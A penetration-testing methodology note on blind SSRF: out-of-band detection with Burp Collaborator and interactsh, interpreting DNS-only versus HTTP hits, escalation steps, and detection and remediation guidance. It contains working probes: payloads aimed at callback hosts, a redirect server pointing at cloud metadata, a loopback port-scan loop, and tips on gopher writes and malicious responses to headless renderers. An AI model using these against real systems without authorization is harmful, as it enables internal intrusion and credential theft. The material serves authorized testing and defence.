# Blind SSRF

Blind SSRF is the case where the server genuinely fetches your URL but never shows you the result, so the only evidence you will ever get is an out-of-band interaction, a timing difference, or a status-code difference.

> [!warning] Authorized use only
> Every technique below makes a production server open outbound connections you chose, from inside its own network, to hosts you control. Out-of-band collectors record the target's public egress IP and often internal hostnames in DNS queries — third-party data leaving the client's estate to a server you or a vendor operate. Confirm in writing that out-of-band testing is permitted, that the collector you intend to use (public Burp Collaborator, a self-hosted interactsh, your own nameserver) is acceptable to the client, and that internal-range probing is in scope. Never use retrieved credentials or pivot beyond what the rules of engagement authorise.

---

## Overview

PortSwigger's Web Security Academy defines the class precisely: *"Blind SSRF vulnerabilities arise when an application can be induced to issue a back-end HTTP request to a supplied URL, but the response from the back-end request is not returned in the application's front-end response."*

That separates two things beginners conflate. **The request happens** — the vulnerability is real, the server connected somewhere on your instruction. **The response does not come back** — your read channel is gone, and everything from here is inferred from side effects.

Blind SSRF is the normal case, not the exceptional one. The vulnerable primitive is rarely an image proxy that streams bytes back; it is a webhook registration, a "notify this URL on completion" field, a PDF renderer, a link-preview unfurler, an avatar import, an XML parser, or an SSO metadata URL. All of those fetch server-side and discard the body.

The three in-band oracles developed in [[Server-Side-Request-Forgery]] — error-based, boolean-based, and time-based — remain the right first move when the endpoint is synchronous. This note covers what to do when even those are gone.

PortSwigger is explicit that the impact is *"often lower than fully informed SSRF vulnerabilities because of their one-way nature."* Your job is to work out how much lower, and prove it rather than assert it.

---

## The asynchronous case: why the in-band oracles vanish

A webhook registration endpoint stores a URL and a background worker delivers to it later.

```http
POST /api/v2/webhooks HTTP/1.1
Host: app.example.net
Content-Type: application/json
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.REDACTED
Content-Length: 68

{"event":"invoice.paid","url":"https://hooks.example.org/inbound"}
```

```http
HTTP/1.1 202 Accepted
Content-Type: application/json
Content-Length: 52

{"id":"wh_8f21c4","status":"pending_verification"}
```

| Oracle | Why it fails here |
|---|---|
| Error-based | The worker's exception is logged server-side; the API returned `202` before the fetch was attempted. |
| Boolean-based | The body is fixed JSON. Length varies by random ID, not by target. |
| Time-based | The response is returned *before* the fetch runs. Latency is decoupled from target reachability. |

The only remaining channel is the fetch itself, observed from the destination end. That is out-of-band (OAST) testing.

---

## Out-of-band detection with Burp Collaborator

Collaborator exists for this. PortSwigger frames its purpose as detecting *"invisible vulnerabilities"* that lack *"error messages," "differences in application output,"* or *"detectable time delays"* — an exact description of asynchronous blind SSRF.

Collaborator gives you a unique subdomain of a domain whose authoritative nameserver it controls. The Burp documentation states: *"Currently, the domains in use are `*.burpcollaborator.net` or `*.oastify.com`."* Because Collaborator is authoritative for the zone, it sees the DNS query even if the resulting HTTP connection never leaves the target network.

```http
POST /api/v2/webhooks HTTP/1.1
Host: app.example.net
Content-Type: application/json
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.REDACTED
Content-Length: 86

{"event":"invoice.paid","url":"http://k7x2m9qp4rzt1v8ncb3d.oastify.com/probe"}
```

Burp polls the Collaborator server automatically every 60 seconds; **Poll now** forces it. The Collaborator tab filters interactions by **HTTP**, **DNS**, and **SMTP**.

### Use a distinct payload per injection point

The most common mistake is reusing one payload across twenty parameters, getting a hit, and having no idea which parameter caused it. Every candidate sink gets its own subdomain, and you keep a mapping.

```text
k7x2m9qp4rzt1v8ncb3d.oastify.com  ->  POST /api/v2/webhooks   {"url"}
p3f8w1zq6ykd0mhs5rtu.oastify.com  ->  POST /api/v2/webhooks   {"callback_url"}
c9n4b7xj2lqe5aowd8vt.oastify.com  ->  PUT  /profile           avatar_url=
r2t6y9uh4kjm8pzq0xsw.oastify.com  ->  GET  /render?target=
b5v1c8nk3wqz7dmy2opf.oastify.com  ->  Referer: header on /
```

Blind SSRF also turns up in places that do not look like URL fields: the `Referer`, `X-Forwarded-For`, `X-Forwarded-Host`, `Forwarded`, and `True-Client-IP` headers; the domain part of an email address in an invite field (`user@k7x2m9qp4rzt1v8ncb3d.oastify.com`, which catches MX lookups and SMTP hits); XML bodies, SVG uploads, and Office/PDF documents with remote templates; and anything the application later renders to an image or PDF, since headless-browser renderers fetch every subresource.

> [!tip] Correlate with the sink's schedule
> An interaction arriving ninety seconds after your request is still your interaction. Note the time you sent each payload and do not dismiss a slow hit as noise.

---

## DNS-only versus full HTTP interaction

This is the highest-value diagnostic in blind SSRF, and it is routinely misread.

### A DNS-only hit

PortSwigger states it directly: observing DNS lookups without subsequent HTTP requests typically indicates *"the application attempted to make an HTTP request to the domain, which caused the initial DNS lookup, but the actual HTTP request was blocked by network-level filtering."*

```text
Type    Payload                                Source IP        Time
DNS     k7x2m9qp4rzt1v8ncb3d.oastify.com       203.0.113.44     14:02:11
DNS     k7x2m9qp4rzt1v8ncb3d.oastify.com       203.0.113.44     14:02:11
```

Two queries (typically `A` and `AAAA`), no HTTP. Read that as: **the vulnerability is confirmed** — nothing else resolves a random subdomain only you know; **the resolver's egress is `203.0.113.44`**, often a NAT gateway rather than the application host; and **outbound TCP is filtered** while DNS is not.

Egress filtering working is awkward for you but does *not* mean the SSRF is harmless. Internal targets are still reachable — the filter blocks outbound, not inbound-to-internal. Pivot immediately to `127.0.0.1`, `169.254.169.254`, and RFC 1918 space, and fall back to timing and status-code oracles for those.

### A full HTTP hit

```text
Type    Payload                                Source IP        Time
DNS     p3f8w1zq6ykd0mhs5rtu.oastify.com       203.0.113.44     14:07:33
HTTP    p3f8w1zq6ykd0mhs5rtu.oastify.com       198.51.100.9     14:07:33
```

The captured request is a free intelligence dump:

```http
GET /probe HTTP/1.1
Host: p3f8w1zq6ykd0mhs5rtu.oastify.com
User-Agent: python-requests/2.32.5
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
```

| Observation | What it tells you |
|---|---|
| `python-requests/2.32.5` | Follows redirects by default; supports only `http`/`https` — no `gopher://`, no `dict://`. |
| `Go-http-client/1.1` | Go `net/http`. Follows redirects (up to 10). Strict URL parsing. |
| `curl/8.x`, `libcurl` | The most permissive: often `file://`, `gopher://`, `dict://`, `ldap://` compiled in. Redirects only with `-L` / `CURLOPT_FOLLOWLOCATION`. |
| `Java/17.0.x`, `Apache-HttpClient` | Worth testing `file://` and `netdoc://`. |
| `HeadlessChrome/…` | A *browser* is fetching your content and will execute JavaScript. A much larger primitive. |
| HTTP source IP differs from DNS source IP | Separate egress paths — often a forward proxy that may enforce its own allow-list. |

> [!note] The absent second request
> If your payload is fetched but a follow-up to a second Collaborator domain (via a 302) never arrives, redirects are not being followed. That single fact decides whether the open-redirect chain in [[SSRF-Filter-Bypass]] is available to you.

### The two-stage redirect probe

```python
#!/usr/bin/env python3
# redirect-probe.py — answers "does the fetcher follow redirects, and how far?"
from http.server import BaseHTTPRequestHandler, HTTPServer

TARGET = "http://p3f8w1zq6ykd0mhs5rtu.oastify.com/stage2"

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print(f"[hit] {self.client_address[0]} {self.command} {self.path}")
        for k, v in self.headers.items():
            print(f"      {k}: {v}")
        self.send_response(302)
        self.send_header("Location", TARGET)
        self.end_headers()

    def log_message(self, *a):   # suppress the default access log
        pass

HTTPServer(("0.0.0.0", 8080), H).serve_forever()
```

A `stage2` interaction means redirects are followed. Change `TARGET` to `http://169.254.169.254/latest/meta-data/` and you have tested the metadata path without ever sending that string to the application's validator.

---

## Self-hosted and non-Burp alternatives

Burp Collaborator requires Burp Professional and routes interaction metadata through PortSwigger's infrastructure. Some engagements forbid one or both.

### interactsh

`interactsh-client` is installed on this machine at `/usr/local/bin/interactsh-client`; the flags below are quoted from its real `-h` output.

```bash
# Generate 5 payloads, show only DNS interactions, write JSONL to a file.
interactsh-client -n 5 -dns-only -json -o ssrf-oast.jsonl
```

```bash
# Private server with an auth token, fast polling, session file so payloads
# survive a client restart.
interactsh-client -s oast.yourdomain.tld -t "$INTERACTSH_TOKEN" \
                  -pi 2 -sf .interactsh-session -v
```

| Flag | Help text |
|---|---|
| `-s, -server string` | interactsh server(s) to use (default `oast.pro,oast.live,oast.site,oast.online,oast.fun,oast.me`) |
| `-n, -number int` | number of interactsh payload to generate (default 1) |
| `-t, -token string` | authentication token to connect protected interactsh server |
| `-pi, -poll-interval int` | poll interval in seconds to pull interaction data (default 5) |
| `-dns-only` / `-http-only` / `-smtp-only` | display only that interaction type in CLI output |
| `-sf, -session-file string` | store/read from session file |
| `-o string` / `-json` / `-v` | output file / JSONL output / verbose interaction |

The *default* servers are public shared infrastructure with the same disclosure considerations as public Collaborator. `-s` plus `-t` is what makes it a private collector.

### A bare nameserver you control

The lowest-dependency option, and the one that always works when a client insists. Delegate `oast.yourdomain.tld` to a VPS you own and log every query.

```bash
# Log every DNS query hitting this host, including query name and source.
sudo tcpdump -i any -n -s0 'udp port 53' -A
```

```bash
# Minimal catch-all HTTP collector that prints the full request.
sudo socat -v TCP-LISTEN:80,reuseaddr,fork \
     SYSTEM:'printf "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"'
```

### Wildcard-DNS services

For the narrower question "does the fetcher connect to whatever DNS tells it?", public wildcard resolvers need no infrastructure. All verified live against `1.1.1.1`:

```bash
dig +short A localtest.me @1.1.1.1                 # 127.0.0.1
dig +short A 127.0.0.1.nip.io @1.1.1.1             # 127.0.0.1
dig +short A 169.254.169.254.nip.io @1.1.1.1       # 169.254.169.254
dig +short A spoofed.burpcollaborator.net @1.1.1.1 # 127.0.0.1
```

`spoofed.burpcollaborator.net` is maintained by PortSwigger and named in their SSRF material for exactly this. These give you a *hostname* reaching loopback or link-local, defeating any filter that inspects the URL string — but they give you no interaction log, so use them for bypass testing, not detection.

> [!caution] Third-party DNS is a disclosure channel
> Using `nip.io` or a public interactsh server means that operator sees the target's resolver IP and the timing of your test. On a sensitive engagement, self-host.

---

## What you can and cannot learn blind

Being honest about this is what separates a credible report from a speculative one.

**You can learn:** that the vulnerability exists; the egress IP of the resolver and often of the HTTP client; the fetch library, version, and default headers (full HTTP hits only); whether redirects are followed and how far; which URL schemes the client accepts, by pointing `ftp://`, `gopher://`, `dict://` and `file://` at your collector — a `gopher://` connection to your listener is a very significant finding, see [[Protocol-Smuggling-via-SSRF]]; whether outbound egress is filtered, from the DNS-only/HTTP split; internal reachability indirectly, since a timing difference between a fast refusal and a slow timeout is still a port oracle; and sometimes response *content* via DNS, where the fetched data is processed by an XML, Markdown, or SVG pipeline that can be made to emit a second request whose hostname encodes data — the same pattern as [[Lab-Blind-XXE-with-out-of-band-interaction]].

**You cannot learn:** response bodies from internal hosts, without a secondary channel — no amount of polling gives you `/etc/passwd`; response headers or status codes directly (you can infer a status class from timing or side effects, but you are inferring); cloud metadata credentials in the general case, since they arrive in a body you never see — the biggest impact gap between blind and in-band SSRF, and why [[SSRF-to-Cloud-Metadata]] escalation usually needs a second primitive; and whether an internal service *processed* your request rather than merely accepting the TCP connection.

> [!important] Do not overclaim
> "SSRF allows retrieval of AWS IAM credentials" is false if you only ever saw a DNS query. Write what you observed, then write reachable impact as a separate, clearly-labelled assessment. *"Confirmed server-side fetch of attacker-controlled URLs; outbound HTTP is egress-filtered; internal reachability not yet demonstrated"* is a good finding. An inflated one gets the whole report discounted.

---

## Escalating blind SSRF to something demonstrable

**1. Establish an internal-reachability oracle.** Even with no body, a difference is a difference.

```bash
for p in 1 22 80 443 3306 6379 8080 8500 9200; do
  t=$(curl -s -o /dev/null -w '%{time_total}' -X POST \
      -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
      --data "{\"event\":\"invoice.paid\",\"url\":\"http://127.0.0.1:$p/\"}" \
      https://app.example.net/api/v2/webhooks)
  printf '%-6s %s\n' "$p" "$t"
done
```

Many "async" endpoints perform a synchronous validation fetch first, and this loop finds it. When they do not, look for the side effect instead: does the webhook's `status` field later change from `pending_verification` to `failed` versus `unreachable`? That field is your oracle.

**2. Turn a DNS-only hit into a full HTTP hit**, because the captured request identifies the library. Try `https://` instead of `http://` (egress on 443 is far more often permitted), a non-standard collector port matching something the target may reach, or a different scheme.

**3. Prove redirect-following, then chain.** Once confirmed, the destination is no longer constrained by the application's validator — combine with [[SSRF-Filter-Bypass]].

**4. Look for a stored or reflected secondary channel.** The fetched content usually ends up *somewhere*: an avatar import stores the bytes as a file you can download; a link-preview unfurler stores the fetched page's `<title>` in a row that renders in the UI; a PDF renderer embeds the fetched page in a document you receive; an error log or job history records the status or first N bytes. Any of these converts blind SSRF back into in-band SSRF, and is usually the fastest route to a high-severity finding.

**5. Exploit a known internal endpoint one-way.** PortSwigger notes blind SSRF can *"probe for vulnerabilities on internal systems"*. A `GET`-triggered admin action (`/admin/users/1/promote`), an unauthenticated internal API that changes state on `GET`, or a `gopher://` write to Redis where the write *is* the impact. Demonstrate the side effect, not a body, and the finding is proven.

**6. Serve a malicious response back to the fetcher.** PortSwigger also notes blind SSRF can *"exploit client-side vulnerabilities"* by returning malicious responses. If your collector logged a headless-browser User-Agent, serve JavaScript that runs inside the target's network with the renderer's origin and network position — a far larger finding than the SSRF itself. If it logged an XML or document library, serve content that triggers XXE or deserialization in it.

---

## Impact

| Scenario | What is actually proven | Typical severity |
|---|---|---|
| DNS interaction only, no HTTP | Server-side fetch of attacker-controlled hostnames; egress filtered | Low–Medium |
| Full HTTP interaction to the internet | Unrestricted outbound fetch; library and redirect behaviour known | Medium |
| Internal reachability via timing or status oracle | Internal port scanning from inside the perimeter | Medium–High |
| Side effect triggered on an internal service | Unauthenticated state change on a system with no external attack surface | High |
| Secondary channel found (avatar, PDF, unfurl title) | Blind SSRF converted to in-band read of internal responses | High–Critical |
| Malicious response served to a headless-browser fetcher | Script execution inside the target network | High–Critical |
| Cloud metadata credentials retrieved | IAM credential theft, account compromise | Critical |

---

## Detection

Blind SSRF is invisible in application responses, so defensive detection happens at the network and DNS layer.

- **Outbound DNS for names nobody in the estate owns.** The highest-fidelity signal available, and it catches the attack even when egress filtering blocks the HTTP request. Alert on newly-observed second-level domains queried by application-tier hosts; twenty distinct 20-character random labels under one apex in a minute is the literal fingerprint of a Collaborator sweep. Give the public OAST domains a named rule: `burpcollaborator.net`, `oastify.com`, `oast.pro`, `oast.live`, `oast.site`, `oast.online`, `oast.fun`, `oast.me`, the `interact.sh` family, plus wildcard resolvers such as `nip.io`, `sslip.io`, `traefik.me`, and `localtest.me`.
- **DNS answers pointing into private, loopback, or link-local space.** A public name resolving to `127.0.0.1`, `169.254.169.254`, or RFC 1918 is never normal for an application resolver. Alert unconditionally — this catches both wildcard-DNS bypasses and DNS rebinding.
- **A web server initiating connections it never normally makes.** Baseline egress per service identity and alert on first-seen destinations rather than volume. A front end whose legitimate egress is a payment API and an object store should never open a socket to an arbitrary internet host, still less to one it resolved thirty seconds earlier — and any connection to `169.254.169.254` or `fd00:ec2::254` from a process that is not the cloud agent deserves its own rule.
- **Sequential-port connection attempts to loopback or RFC 1918.** Many short-lived connections differing only in port is the internal-scan phase; the bimodal timing (fast refusal, slow timeout) stays visible even when payloads are obfuscated.
- **Log the resolved destination, not just the route** — scheme, submitted host, resolved IP, and port for every server-side fetch. Without the resolved IP you cannot retrospectively tell whether `2130706433` or `spoofed.example.com` reached loopback. Route egress-proxy denials to the SIEM as well: every `403` for an off-allow-list destination is an SSRF attempt or a bug.
- **Correlate with cloud audit logs.** An instance role's credentials used from an IP outside the VPC confirms credential theft even when the fetch that stole them was never observed — which is exactly the blind case.

---

## Remediation

The vulnerability is identical to in-band SSRF; only your visibility differs. What changes is priority: controls that shrink the read channel are useless here, and controls that stop the request are everything.

1. **Do not accept a destination URL from the user.** Take an identifier and map it server-side to a URL from a fixed table. Every technique in this note becomes irrelevant. For webhooks this is often achievable by registering destinations out-of-band through an authenticated console with domain verification.
2. **Verify webhook destinations with a challenge–response.** Before delivering, `POST` a random token and require the endpoint to echo it. This proves the submitter controls the destination and makes internal addresses useless without relying on address filtering at all.
3. **Allow-list, never deny-list.** OWASP's SSRF Prevention Cheat Sheet is unambiguous: *"Deny-lists are bypass-prone. Prefer allow-lists."* Validate host and scheme against explicit lists (`https` only, in almost every case). See [[SSRF-Filter-Bypass]] for why the deny-list loses.
4. **Resolve once, validate every returned address, then connect to that address.** Reject loopback, link-local (`169.254.0.0/16`, `fe80::/10`), RFC 1918, CGNAT (`100.64.0.0/10`), multicast, the unspecified address, and the IPv4-mapped IPv6 forms of all of them. Do not re-resolve the name at fetch time — that is the DNS-rebinding hole. OWASP advises the application *"retrieve all the IP addresses behind the domain name provided"* and validate each.
5. **Disable redirect following.** OWASP: *"Disable the support for the following of the redirection in your web client in order to prevent the bypass of the input validation."* If redirects are required, re-run full validation on every hop.
6. **Default-deny egress from the application tier, and restrict outbound DNS too.** Egress filtering that still permits arbitrary DNS leaks — every DNS-based technique above keeps working. Force application-tier resolution through an internal resolver that logs and can refuse private-space answers for public names.
7. **Enforce IMDSv2 with `HttpTokens: required` and `HttpPutResponseHopLimit: 1`.** A blind primitive that can only issue `GET` requests with no header control cannot obtain the v2 session token, which keeps the worst outcome off the table. Pair it with least-privilege instance roles, short credential lifetimes, and no secrets in environment variables — `file:///proc/self/environ` reads those in one request the moment a read channel appears.
8. **Centralise the fetch.** One dedicated egress service implementing controls 3–5, running in a segment with no internal reachability, logging every destination and resolved IP. Scattering the checks through every feature that fetches a URL guarantees one of them is wrong.

---

## References

- PortSwigger Web Security Academy — Blind SSRF vulnerabilities — <https://portswigger.net/web-security/ssrf/blind>
- PortSwigger Web Security Academy — Server-side request forgery (SSRF) — <https://portswigger.net/web-security/ssrf>
- PortSwigger — Burp Collaborator documentation — <https://portswigger.net/burp/documentation/collaborator>
- PortSwigger — Using Burp Collaborator — <https://portswigger.net/burp/documentation/desktop/tools/collaborator>
- ProjectDiscovery — interactsh — <https://github.com/projectdiscovery/interactsh>
- OWASP — Server Side Request Forgery Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>
- OWASP Web Security Testing Guide — Testing for Server-Side Request Forgery — <https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery>
- CWE-918: Server-Side Request Forgery (SSRF) — <https://cwe.mitre.org/data/definitions/918.html>

> [!note] On verified detail
> The `interactsh-client` flag table is quoted from the `-h` output of the binary installed on the authoring machine. The Collaborator domain names, 60-second polling interval, and HTTP/DNS/SMTP interaction filters are quoted from PortSwigger's documentation. The DNS results for `localtest.me`, `nip.io`, and `spoofed.burpcollaborator.net` were resolved live against `1.1.1.1` at the time of writing; wildcard-DNS services change, so re-check before relying on them.

---

## Related

- [[Server-Side-Request-Forgery]] — the parent technique, the vulnerable PHP lab code, and the error/boolean/time-based oracles this note falls back on.
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — the URL collection to aim a confirmed blind primitive at.
- [[SSRF-Filter-Bypass]] — what to do when the destination is validated before the fetch; supplies the redirect and DNS-rebinding chains referenced above.
- [[SSRF-to-Cloud-Metadata]] — the highest-impact escalation target, and why blind SSRF usually cannot reach it unaided.
- [[Protocol-Smuggling-via-SSRF]] — turning a confirmed fetch into arbitrary bytes on an internal TCP service, where the side effect is the proof.
- [[Routing-Based-SSRF]] — the same class reached through a `Host`-routing reverse proxy rather than a URL parameter.
- [[SSRF-via-Flawed-Request-Parsing]] — front-end/back-end parsing disagreement as an SSRF primitive.
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — the same OAST methodology applied to a different injection class.
- [[Lab-Blind-XXE-with-out-of-band-interaction]] — worked lab using Collaborator against an entity-resolving XML parser.
- [[XML-eXternal-entity(XXE)-Injection]] — XML parsers as a first-class blind SSRF primitive.
- [[Burp-Suite]] — the tooling note for the proxy that hosts Collaborator.
- [[Generic-Payloads]] — metacharacter probes for locating the injectable parameter before you aim anything at it.
- Blind SSRF in APIs — the same out-of-band confirmation discipline applied to JSON endpoints and webhook registration.
